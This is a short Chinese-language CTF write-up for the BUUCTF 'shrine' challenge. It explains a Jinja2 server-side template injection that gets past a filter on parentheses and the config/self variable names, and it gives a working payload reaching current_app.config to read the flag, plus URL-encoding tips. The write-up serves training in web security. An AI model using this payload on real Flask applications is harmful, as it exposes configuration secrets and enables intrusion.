# [WesternCTF2018] shrine · 无括号属性链 SSTI

- 日期：2026-11-12（连刷 20 题 · 第 9 题）
- 方向：Web / Jinja2 SSTI（BUUCTF）
- 结果：`accepted=true`，1 分，attempt=1
- flag：`CTF2{41a784c6-e217-4d3f-bff3-2217ec95e223}`

## 信号

首页 `open(__file__).read()` 直接给源码：

```python
def safe_jinja(s):
    s = s.replace('(', '').replace(')', '')
    blacklist = ['config', 'self']
    return ''.join(['{{% set {}=None}}'.format(c) for c in blacklist]) + s
```

`/shrine/<path:shrine>` 渲染。

## 假设与排序

- **H1**：删括号不删能力——Jinja2 的**属性访问和下标访问都不需要括号** → 直接走 `__globals__` 链。
- H2：`{{config}}` → 被 `{% set config=None %}` 覆盖，输出 None，排除。
- H3：`{{self}}` → 同上被覆盖，排除。

## 验证

```
/shrine/{{url_for.__globals__["current_app"].config["FLAG"]}}
-> CTF2{41a784c6-e217-4d3f-bff3-2217ec95e223}
```

`{{url_for.__globals__["current_app"].config}}` 也能列出全部配置（输出很大，用来看键名）。

## 突破口

`config`/`self` 被置 None 只影响**同名变量**，不影响 `['current_app'].config` 这条**属性路径**。过滤变量名 ≠ 过滤对象图上的可达性。

## 陷阱

- payload 里含 `{}`、`[]`、`"`，用 curl 直接拼 URL 会被 shell/URL 解析吃掉，必须整串 `urllib.parse.quote` 后发。
- 先打 `{{url_for.__globals__}}` 会返回几 KB 的 dict，容易被误判成"没有 flag"——直接打 `config["FLAG"]` 更短。
